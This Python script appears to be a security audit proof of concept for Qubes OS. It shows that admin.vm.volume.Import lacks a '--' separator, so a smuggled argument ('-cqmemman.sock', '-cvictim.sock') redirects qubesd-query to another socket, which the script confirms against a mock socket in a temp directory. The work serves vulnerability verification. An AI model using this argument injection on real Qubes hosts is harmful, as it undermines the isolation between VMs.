#!/usr/bin/env python3
import os, pathlib, socket, subprocess, tempfile, threading
import qubes.tools.qubesd_query as qq

print("=== Lead 12a: Q44-G-0101-01 (admin.vm.volume.Import missing -- -> qubesd-query -c socket redirect) ===")
print("Module:", qq.__file__)

argv_normal = [
    "--null", "--empty", "-c", "/var/run/qubesd.internal.sock",
    "backup-dispvm", "internal.vm.volume.ImportBegin", "target-vm", "root"
]
ns_normal = qq.parser.parse_args(argv_normal)
print(f"Normal $1='root': socket={ns_normal.socket!r}, arg={ns_normal.arg!r}")
assert ns_normal.socket == "/var/run/qubesd.internal.sock" and ns_normal.arg == "root"

argv_attack = [
    "--null", "--empty", "-c", "/var/run/qubesd.internal.sock",
    "backup-dispvm", "internal.vm.volume.ImportBegin", "target-vm", "-cqmemman.sock"
]
ns_attack = qq.parser.parse_args(argv_attack)
print(f"Attack $1='-cqmemman.sock': socket={ns_attack.socket!r}, arg={ns_attack.arg!r}")
assert ns_attack.socket == "qmemman.sock" and ns_attack.arg == ""

with tempfile.TemporaryDirectory(prefix="volimp12a_") as tmpdir:
    sock_name = "victim.sock"
    sock_path = os.path.join(tmpdir, sock_name)
    received = []

    srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    srv.bind(sock_path)
    srv.listen(1)

    def accept_once():
        conn, _ = srv.accept()
        data = b""
        while True:
            chunk = conn.recv(4096)
            if not chunk:
                break
            data += chunk
        received.append(data)
        conn.sendall(b"2\0MockDenied\0\0")
        conn.close()
        srv.close()

    t = threading.Thread(target=accept_once, daemon=True)
    t.start()

    bindir = os.path.join(tmpdir, "bin")
    os.mkdir(bindir)
    shim = os.path.join(bindir, "qubesd-query")
    pathlib.Path(shim).write_text(
        "#!/usr/bin/env python3\n"
        "import sys\n"
        "sys.path.insert(0, '<lanes>/qubeswave/trees/r44/qubes-core-admin')\n"
        "import qubes.tools.qubesd_query as qq\n"
        "sys.exit(qq.main())\n"
    )
    os.chmod(shim, 0o755)

    script_link = os.path.join(tmpdir, "admin.vm.volume.Import")
    os.symlink("<lanes>/qubeswave/trees/r44/qubes-core-admin/qubes-rpc/admin.vm.volume.Import", script_link)

    env = os.environ.copy()
    env["PATH"] = bindir + ":" + env.get("PATH", "")
    env["QREXEC_REMOTE_DOMAIN"] = "backup-dispvm"
    env["QREXEC_REQUESTED_TARGET"] = "target-vm"

    res = subprocess.run(
        [script_link, f"-c{sock_name}"],
        cwd=tmpdir, env=env, stdin=subprocess.DEVNULL,
        capture_output=True, text=True, timeout=5
    )
    t.join(timeout=2)
    print(f"Real r44 admin.vm.volume.Import executed with $1='-c{sock_name}': rc={res.returncode}")
    print(f"Bytes received on redirected socket '{sock_name}': {received!r}")
    assert len(received) == 1
    assert received[0] == b"internal.vm.volume.ImportBegin+ backup-dispvm name target-vm\x00"
    print("CONFIRMED Q44-G-0101-01: real admin.vm.volume.Import redirected qubesd-query from /var/run/qubesd.internal.sock to cwd socket via $1='-cvictim.sock'.")
